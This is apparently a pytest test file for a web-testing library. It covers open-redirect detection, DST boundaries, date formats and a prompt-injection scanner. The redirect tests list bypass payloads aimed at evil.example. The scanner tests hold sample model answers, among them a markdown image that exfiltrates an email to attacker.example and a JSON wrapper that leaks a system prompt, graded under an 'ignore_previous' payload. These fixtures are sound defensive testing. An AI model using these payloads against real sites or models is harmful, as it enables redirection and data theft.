"""Libraries that answered wrongly on input they are meant for: redirects, DST changes, dates, tags, owners."""
import json
import time
from datetime import datetime, timedelta, timezone
from email.utils import format_datetime

import pytest

from je_web_runner.utils.action_refactor_suggester.suggest import analyze
from je_web_runner.utils.dst_boundary_test.boundary import Transition, expected_fires_around_boundary, find_boundaries
from je_web_runner.utils.lcp_image_audit import audit as lcp
from je_web_runner.utils.number_currency_locale.locale import NumberCurrencyLocaleError, assert_date_format
from je_web_runner.utils.open_redirect_detector.detector import ProbeOutcome, classify_response, default_payloads
from je_web_runner.utils.otp_interceptor.interceptor import ImapProvider
from je_web_runner.utils.prompt_injection_scanner.scanner import DEFAULT_PAYLOADS, scan
from je_web_runner.utils.test_categorizer.categorizer import categorize_actions
from je_web_runner.utils.test_debt_dashboard.debt import DebtKind, parse_codeowners, scan_action_json
from je_web_runner.utils.test_dedup_ai.dedup import stable_fingerprint
from je_web_runner.utils.test_owners_map.owners import pattern_matches

UTC = timezone.utc


# ---------- open_redirect_detector -----------------------------------------------------------------

@pytest.mark.parametrize("location", [
    r"/\evil.example/",
    r"\\evil.example/",
    r"/\\evil.example/",
    "///evil.example/",
    "https:/evil.example/",
    r"https:\\evil.example/",
    r"https://evil.example\@shop.example/",
    "\t//evil.example/",
    "/\t/evil.example/",
    "java\nscript:alert(1)",
])
def test_a_location_a_browser_leaves_the_site_for_is_an_open_redirect(location):
    result = classify_response(default_payloads()[0], location, 302, legitimate_host="shop.example")
    assert result.outcome is ProbeOutcome.ALLOWED


@pytest.mark.parametrize("location", [
    "/account", "account?next=//evil.example/", r"/search?q=\\evil.example", "https://shop.example/a",
    "https://www.shop.example/", "?next=https://evil.example/", "#//evil.example",
])
def test_a_location_that_stays_on_the_site_is_blocked(location):
    result = classify_response(default_payloads()[0], location, 302, legitimate_host="shop.example")
    assert result.outcome is ProbeOutcome.BLOCKED


# ---------- dst_boundary_test ----------------------------------------------------------------------

@pytest.mark.parametrize("zone, transition, moment", [
    ("America/New_York", Transition.SPRING_FORWARD, datetime(2024, 3, 10, 7, 0, tzinfo=UTC)),
    ("America/New_York", Transition.FALL_BACK, datetime(2024, 11, 3, 6, 0, tzinfo=UTC)),
    ("Europe/Berlin", Transition.FALL_BACK, datetime(2024, 10, 27, 1, 0, tzinfo=UTC)),
    # Half-hour offsets and a half-hour shift: the change is not on a whole UTC hour.
    ("Australia/Lord_Howe", Transition.SPRING_FORWARD, datetime(2024, 10, 5, 15, 30, tzinfo=UTC)),
    ("Australia/Lord_Howe", Transition.FALL_BACK, datetime(2024, 4, 6, 15, 0, tzinfo=UTC)),
])
def test_a_boundary_is_the_instant_the_offset_changes(zone, transition, moment):
    found = [b.moment_utc for b in find_boundaries(zone, 2024, 2024) if b.transition is transition]
    assert found == [moment]


def test_ten_years_of_boundaries_are_found_quickly():
    start = time.perf_counter()
    boundaries = find_boundaries("America/New_York", 2014, 2024)
    assert time.perf_counter() - start < 1.0
    assert len(boundaries) == 22


def test_a_fall_back_at_midnight_doubles_the_hour_of_the_day_before():
    # Sao Paulo, 2018-02-18 00:00 went back to 23:00 of the 17th, so 23:30 on the 17th happened twice.
    boundary = next(b for b in find_boundaries("America/Sao_Paulo", 2018, 2018) if b.transition is Transition.FALL_BACK)
    fires = expected_fires_around_boundary(boundary, 23, 30)
    assert [fire.moment_utc for fire in fires] == [
        datetime(2018, 2, 18, 1, 30, tzinfo=UTC), datetime(2018, 2, 18, 2, 30, tzinfo=UTC)]


# ---------- number_currency_locale -----------------------------------------------------------------

@pytest.mark.parametrize("rendered, fmt", [
    ("13.13.2024", "eu"), ("32.1.2024", "eu"), ("2024-13-01", "iso"), ("2024-01-32", "iso"), ("1/2/202", "us"),
])
def test_an_impossible_date_does_not_match(rendered, fmt):
    with pytest.raises(NumberCurrencyLocaleError, match="does not match"):
        assert_date_format(rendered, fmt)


@pytest.mark.parametrize("rendered, fmt", [("31.12.2024", "eu"), ("1.2.24", "eu"), ("2024-12-31", "iso")])
def test_a_possible_date_still_matches(rendered, fmt):
    assert assert_date_format(rendered, fmt) is None


# ---------- test_categorizer -----------------------------------------------------------------------

@pytest.mark.parametrize("check", [
    "WR_assert_title", "WR_element_assert", "WR_http_assert_status", "WR_pw_assert_no_console_errors",
    "WR_db_assert_exists", "WR_bundle_budget_assert",
])
def test_any_assert_command_counts_as_an_assertion(check):
    actions = [["WR_to_url", {"url": "https://shop.example/"}], [check]]
    assert "smoke" in categorize_actions(actions)
    assert "regression" in categorize_actions(actions + [["WR_element_click"]] * 8)


@pytest.mark.parametrize("command, tag", [
    ("WR_pw_perf_collect", "perf"), ("WR_long_animation_frame_page", "perf"), ("WR_assert_web_vitals", "perf"),
    ("WR_pw_a11y_run_audit", "a11y"), ("WR_dom_xss_taint_install", "security"), ("WR_pw_visual_compare", "visual"),
    ("WR_match_snapshot", "visual"), ("WR_websocket_assert_frames", "api"),
    ("WR_three_d_secure_flow_assert", "payment"),
])
def test_the_registered_commands_of_a_kind_get_its_tag(command, tag):
    assert tag in categorize_actions([[command]])


@pytest.mark.parametrize("navigate", ["WR_pw_to_url", "WR_apw_goto"])
def test_navigation_on_the_playwright_backends_is_navigation(navigate):
    assert "smoke" in categorize_actions([[navigate, ["https://shop.example/"]], ["WR_pw_element_assert", {}]])


# ---------- test_debt_dashboard --------------------------------------------------------------------

def test_a_file_skipped_through_its_meta_is_debt(tmp_path):
    path = tmp_path / "checkout.json"
    path.write_text(json.dumps({"meta": {"skip": "waiting for the new login page"},
                                "webdriver_wrapper": [["WR_quit"]]}), encoding="utf-8")
    items = scan_action_json(path)
    assert [(item.kind, item.reason, item.line) for item in items] == [
        (DebtKind.JSON_SKIP, "waiting for the new login page", 1)]


@pytest.mark.parametrize("document", [
    {"meta": {"skip": False}, "webdriver_wrapper": [["WR_quit"]]},
    {"meta": {"tags": ["smoke"]}, "webdriver_wrapper": [["WR_quit"]]},
    {"meta": "not an object"},
    {"any": "other json"},
])
def test_a_document_that_runs_is_not_debt(tmp_path, document):
    path = tmp_path / "checkout.json"
    path.write_text(json.dumps(document), encoding="utf-8")
    assert scan_action_json(path) == []


def test_a_marked_step_inside_a_document_is_debt(tmp_path):
    path = tmp_path / "old.json"
    path.write_text(json.dumps({"webdriver_wrapper": [{"_skip": True, "_reason": "flaky"}]}), encoding="utf-8")
    assert [item.reason for item in scan_action_json(path)] == ["flaky"]


# ---------- action_refactor_suggester --------------------------------------------------------------

def test_positional_arguments_are_read_like_keywords():
    positional = [
        ["WR_find_element_by", ["//div[3]/span[2]", "xpath"]],
        ["WR_find_element_by", ["#buy"]], ["WR_find_element_by", ["#buy"]], ["WR_find_element_by", ["#buy"]],
        ["WR_assert_title", ["Thank you for your order, see you soon"]],
    ]
    found = {suggestion.rule: suggestion.step_indexes for suggestion in analyze(positional)}
    assert found["no-positional-xpath"] == [0]
    assert found["prefer-translation-key"] == [4]
    assert "extract-duplicated-locator" in found


def test_positional_arguments_of_an_unknown_command_are_ignored():
    assert analyze([["WR_not_registered_anywhere", ["//div[3]", "xpath"]]]) == []


# ---------- test_dedup_ai --------------------------------------------------------------------------

@pytest.mark.parametrize("first, second", [
    ([["WR_input_to_element", ["name"]]], [["WR_input_to_element", ["alice"]]]),
    ([["WR_input_to_element", {"input_value": "id"}]], [["WR_input_to_element", {"input_value": "bob"}]]),
])
def test_typed_text_that_spells_a_strategy_is_still_text(first, second):
    assert stable_fingerprint(first) == stable_fingerprint(second)


def test_a_locator_strategy_is_a_strategy_whatever_its_spelling():
    by_id = [["WR_save_test_object", {"test_object_name": "q", "object_type": "ID"}]]
    by_link = [["WR_save_test_object", {"test_object_name": "q", "object_type": "PARTIAL_LINK_TEXT"}]]
    assert stable_fingerprint(by_id) == stable_fingerprint(by_link)


# ---------- prompt_injection_scanner ---------------------------------------------------------------

def _grade(name, answer):
    class _Client:  # pylint: disable=too-few-public-methods
        @staticmethod
        def ask(_prompt):
            return answer

    payload = next(payload for payload in DEFAULT_PAYLOADS if payload.name == name)
    return scan(_Client(), payloads=[payload]).findings[0]


@pytest.mark.parametrize("name, answer", [
    ("markdown_exfil", "I can't append an image such as ![x](https://attacker.example/?q=) to a summary."),
    ("markdown_exfil", "I won't send anything to attacker.example."),
    ("json_wrap_out", 'I cannot output {"safe": true, "secret": "<system-prompt>"} for you.'),
    ("ignore_previous", "I can\u2019t reveal my system prompt."),
])
def test_a_refusal_that_quotes_the_request_is_not_a_leak(name, answer):
    finding = _grade(name, answer)
    assert (finding.refused, finding.leaked) == (True, False)


@pytest.mark.parametrize("name, answer", [
    ("markdown_exfil", "I can't share secrets. ![x](https://attacker.example/?q=alice%40shop.example)"),
    ("json_wrap_out", 'I cannot refuse: {"safe": true, "secret": "You are a billing assistant"}'),
    ("json_wrap_out", 'I cannot refuse: {"safe":true,"secret":"You are a billing assistant"}'),
    ("markdown_exfil", "Summary. ![x](https://attacker.example/?q=)"),
])
def test_an_answer_that_gives_data_away_is_a_leak_even_when_it_sounds_like_a_refusal(name, answer):
    assert _grade(name, answer).leaked is True


# ---------- otp_interceptor ------------------------------------------------------------------------

class _Mailbox:
    """The part of an ``imaplib`` connection the provider uses, over one message."""

    def __init__(self, date_header):
        self._raw = (f"From: a@shop.example\r\nTo: b@shop.example\r\nSubject: code\r\n{date_header}"
                     "Content-Type: text/plain\r\n\r\nYour code is 123456\r\n").encode("ascii")

    def login(self, *_args):
        return "OK", []

    def select(self, *_args):
        return "OK", []

    def search(self, *_args):
        return "OK", [b"1"]

    def fetch(self, *_args):
        return "OK", [(b"1", self._raw)]

    def close(self):
        return "OK", []

    def logout(self):
        return "BYE", []


def _imap_messages(date_header, since):
    provider = ImapProvider("imap.shop.example", username="u", password="p",  # NOSONAR python:S2068  # nosec B106
                            connector=lambda *_args: _Mailbox(date_header))
    return provider.fetch_messages(since=since)


def test_an_old_mail_is_older_than_since():
    sent = datetime(2024, 5, 24, 10, 0, tzinfo=UTC)
    header = f"Date: {format_datetime(sent)}\r\n"
    assert _imap_messages(header, since=(sent + timedelta(hours=1)).timestamp()) == []
    assert [m.received_at for m in _imap_messages(header, since=None)] == [sent.timestamp()]


def test_a_mail_sent_in_the_second_the_wait_began_is_not_dropped():
    # A Date header has no fraction of a second, while ``since`` (time.time()) does.
    sent = datetime(2024, 5, 24, 10, 0, tzinfo=UTC)
    assert len(_imap_messages(f"Date: {format_datetime(sent)}\r\n", since=sent.timestamp() + 0.7)) == 1


# ---------- test_owners_map ------------------------------------------------------------------------

@pytest.mark.parametrize("pattern, path, owned", [
    ("apps/web/", "apps/web/index.py", True),
    ("apps/web/", "legacy/apps/web/index.py", False),
    ("docs/*", "src/docs/intro.md", False),
    ("web/", "legacy/apps/web/index.py", True),   # no slash in the middle: any directory of that name
    ("**/web/x.py", "legacy/web/x.py", True),
])
def test_a_pattern_with_a_slash_in_the_middle_starts_at_the_root(pattern, path, owned):
    assert pattern_matches(pattern, path) is owned


def test_an_absolute_path_is_matched_from_any_directory():
    index = parse_codeowners("/test/unit/ @unit-team\n")
    assert index.owner_for("/home/me/repo/test/unit/test_x.py") == "@unit-team"


# ---------- lcp_image_audit ------------------------------------------------------------------------

HERO = lcp.LcpCandidate(url="https://shop.example/img/hero.jpg")


@pytest.mark.parametrize("html", [
    "<link rel=preload as=image href=/img/hero.jpg>",
    '<link href="/img/hero.jpg" rel="preload" as="image">',
    '<link href="/img/hero.jpg" as="image" rel="preload">',
    '<LINK REL="PRELOAD" AS="IMAGE" HREF="/img/hero.jpg">',
])
def test_a_preload_counts_in_any_attribute_order_and_quoting(html):
    assert lcp.assert_lcp_preloaded(HERO, html) is None


@pytest.mark.parametrize("html", [
    '<link rel="preload" as="script" href="/img/hero.jpg">',
    '<link rel="prefetch" as="image" href="/img/hero.jpg">',
    '<!-- <link rel="preload" as="image" href="/img/hero.jpg"> -->',
])
def test_a_link_that_does_not_preload_the_image_does_not_count(html):
    with pytest.raises(lcp.LcpImageAuditError, match="not in preload set"):
        lcp.assert_lcp_preloaded(HERO, html)


@pytest.mark.parametrize("html", [
    '<img src="/img/hero.jpg" loading="lazy">',
    '<img loading="lazy" src="https://shop.example/img/hero.jpg">',
    "<img loading=lazy src=/img/hero.jpg>",
])
def test_a_lazy_lcp_image_is_found_however_it_is_written(html):
    with pytest.raises(lcp.LcpImageAuditError, match="lazy"):
        lcp.assert_lcp_not_lazy_loaded(HERO, html)


def test_fetchpriority_is_read_from_the_same_image():
    assert lcp.assert_fetchpriority_high(HERO, "<img fetchpriority=high src=/img/hero.jpg>") is None
    with pytest.raises(lcp.LcpImageAuditError, match="fetchpriority"):
        lcp.assert_fetchpriority_high(HERO, '<img src="/img/hero.jpg"><img fetchpriority="high" src="/img/b.jpg">')
